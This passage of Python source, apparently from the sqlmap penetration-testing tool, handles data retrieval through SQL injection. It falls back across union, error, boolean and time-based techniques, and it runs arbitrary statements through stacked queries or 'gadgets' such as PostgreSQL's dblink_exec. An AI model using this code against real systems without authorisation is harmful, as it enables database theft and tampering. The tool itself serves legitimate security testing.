                        and (_pageCharsetCorrupted(value) or _looksLikeMisdecodedUtf8(value))):
                    warnMsg = "retrieved data appears corrupted because of a charset mismatch between the "
                    warnMsg += "DBMS and the web page. Re-fetching using hexadecimal encoding"
                    singleTimeWarnMessage(warnMsg)

                    conf.hexConvert = True
                    try:
                        _value = _goUnion(query, unpack, dump) if getTechnique() == PAYLOAD.TECHNIQUE.UNION else errorUse(query, dump)
                    finally:
                        conf.hexConvert = False

                    # only adopt the hex re-fetch if it is actually cleaner (Note: some of the values can legitimately
                    # look like corrupted ones - e.g. U+0085): a rare mis-trigger (or a
                    # column whose real charset the hex decode still cannot resolve) must never replace
                    # the original with equal-or-worse data
                    if _value is not None and _pageCharsetCorrupted(_value) + _looksLikeMisdecodedUtf8(_value) < _pageCharsetCorrupted(value) + _looksLikeMisdecodedUtf8(value):
                        value = _value

                if found and conf.dnsDomain:
                    _ = "".join(filterNone(key if isTechniqueAvailable(value) else None for key, value in {'E': PAYLOAD.TECHNIQUE.ERROR, 'Q': PAYLOAD.TECHNIQUE.QUERY, 'U': PAYLOAD.TECHNIQUE.UNION}.items()))
                    warnMsg = "option '--dns-domain' will be ignored "
                    warnMsg += "as faster techniques are usable "
                    warnMsg += "(%s)" % _
                    singleTimeWarnMessage(warnMsg)

            if blind and isTechniqueAvailable(PAYLOAD.TECHNIQUE.BOOLEAN) and not found:
                setTechnique(PAYLOAD.TECHNIQUE.BOOLEAN)

                if expected == EXPECTED.BOOL:
                    value = _goBooleanProxy(booleanExpression)
                else:
                    value = _goInferenceProxy(query, fromUser, batch, unpack, charsetType, firstChar, lastChar, dump)

                count += 1
                found = (value is not None) or (value is None and expectingNone) or count >= MAX_TECHNIQUES_PER_VALUE
                found |= kb.knownAnswers.get(PAYLOAD.TECHNIQUE.BOOLEAN) is True     # Note: already verified (i.e. empty value), while time-based would just waste at least a delay on it

            if time and (isTechniqueAvailable(PAYLOAD.TECHNIQUE.TIME) or isTechniqueAvailable(PAYLOAD.TECHNIQUE.STACKED)) and not found:
                match = re.search(r"\bFROM\b ([^ ]+).+ORDER BY ([^ ]+)", expression)
                kb.responseTimeMode = "%s|%s" % (match.group(1), match.group(2)) if match else None

                if isTechniqueAvailable(PAYLOAD.TECHNIQUE.TIME):
                    setTechnique(PAYLOAD.TECHNIQUE.TIME)
                else:
                    setTechnique(PAYLOAD.TECHNIQUE.STACKED)

                if expected == EXPECTED.BOOL:
                    value = _goBooleanProxy(booleanExpression)
                else:
                    value = _goInferenceProxy(query, fromUser, batch, unpack, charsetType, firstChar, lastChar, dump)
        else:
            errMsg = "none of the injection types identified can be "
            errMsg += "leveraged to retrieve query output"
            raise SqlmapNotVulnerableException(errMsg)

    finally:
        kb.resumeValues = True
        kb.responseTimeMode = None

        conf.tbl = popValue()
        conf.db = popValue()

        if suppressOutput is not None:
            getCurrentThreadData().disableStdOut = popValue()

    kb.safeCharEncode = False

    if value is None and Backend.isDbms(DBMS.MYSQL) and not any((conf.direct, conf.offline, kb.testMode, expectingNone, expected == EXPECTED.BOOL)):
        # Note: table could be the one that is being changed by the vulnerable statement (i.e. "You can't specify target table ... for update in FROM clause")
        tables = [_.group("table") for _ in re.finditer(DERIVABLE_TABLE_REGEX, cleanQuery(expression)) if _.group("table") not in kb.derivedTables]
        if tables:
            kb.derivedTables.update((_, True) for _ in tables)
            value = getValue(expression, blind, union, error, time, fromUser, expected, batch, unpack, resumeValue, charsetType, firstChar, lastChar, dump, suppressOutput, expectingNone, safeCharEncode)
            if value is None:
                kb.derivedTables.update((_, False) for _ in tables)
            return value

    if not any((kb.testMode, conf.dummy, conf.offline, conf.noCast, conf.hexConvert)) and value is None and Backend.getDbms() and conf.dbmsHandler and kb.fingerprinted:
        if conf.abortOnEmpty:
            errMsg = "aborting due to empty data retrieval"
            logger.critical(errMsg)
            raise SystemExit
        else:
            warnMsg = "in case of continuous data retrieval problems you are advised to try "
            warnMsg += "switch '--no-cast'"
            warnMsg += " or switch '--hex'" if hasattr(queries[Backend.getIdentifiedDbms()], "hex") else ""
            singleTimeWarnMessage(warnMsg)

    # Note: value itself has to be left intact (e.g. 0x4100)
    if Backend.isDbms(DBMS.MSSQL) and conf.binaryFields:
        value = applyFunctionRecursively(value, lambda _: _[2:] if isinstance(_, six.text_type) and _.startswith(u"0x") else _)

    # Dirty patch (safe-encoded unicode characters)
    if isinstance(value, six.text_type) and "\\x" in value:
        try:
            candidate = eval(repr(value).replace("\\\\x", "\\x").replace("u'", "'", 1)).decode(conf.encoding or UNICODE_ENCODING)
            if "\\x" not in candidate:
                value = candidate
        except:
            pass

    return extractExpectedValue(value, expected)

def getGadget():
    """
    Returns a 'gadget' (a side-effecting scalar expression usable through a
    regular - e.g. boolean/time-based - injection) that can run an arbitrary
    statement when stacked queries are not available (e.g. dblink_exec() on
    PostgreSQL). Detection is done once and cached inside 'kb.gadget'.
    """

    if kb.gadget is None:
        kb.gadget = False

        dbms = Backend.getIdentifiedDbms()

        if dbms is not None and "gadgets" in queries[dbms]:
            for name, gadget in queries[dbms].gadgets.__dict__.items():
                try:
                    available = checkBooleanExpression(gadget.check)
                except Exception:
                    available = False

                if available:
                    infoMsg = "using '%s' gadget to run statement(s) because " % name
                    infoMsg += "stacked queries are not available"
                    logger.info(infoMsg)

                    kb.gadget = gadget
                    break

    return kb.gadget or None

def goStacked(expression, silent=False):
    if PAYLOAD.TECHNIQUE.STACKED in kb.injection.data:
        setTechnique(PAYLOAD.TECHNIQUE.STACKED)
    else:
        for technique in getPublicTypeMembers(PAYLOAD.TECHNIQUE, True):
            _ = getTechniqueData(technique)
            if _ and "stacked" in _["title"].lower():
                setTechnique(technique)
                break

    expression = cleanQuery(expression)

    if conf.direct:
        return direct(expression, resume=False)

    if PAYLOAD.TECHNIQUE.STACKED not in kb.injection.data:
        gadget = getGadget()

        if gadget:
            warnMsg = "statement execution through a gadget is best-effort "
            warnMsg += "and its result (if any) cannot be retrieved"
            singleTimeWarnMessage(warnMsg)

            payload = getUnicode(gadget.command) % getUnicode(encodeHex(getBytes(expression), binary=False))
            getValue("(%s) IS NOT NULL" % payload, expected=EXPECTED.BOOL, charsetType=CHARSET_TYPE.BINARY, suppressOutput=True, expectingNone=True, resumeValue=False)  # Note: repeated statement has to be executed again
            return

    query = agent.prefixQuery(";%s" % expression)
    query = agent.suffixQuery(query)
    payload = agent.payload(newValue=query)
    Request.queryPage(payload, content=False, silent=silent, noteResponseTime=False, timeBasedCompare="SELECT" in (payload or "").upper())

def checkBooleanExpression(expression, expectingNone=True):
    return getValue(expression, expected=EXPECTED.BOOL, charsetType=CHARSET_TYPE.BINARY, suppressOutput=True, expectingNone=expectingNone)
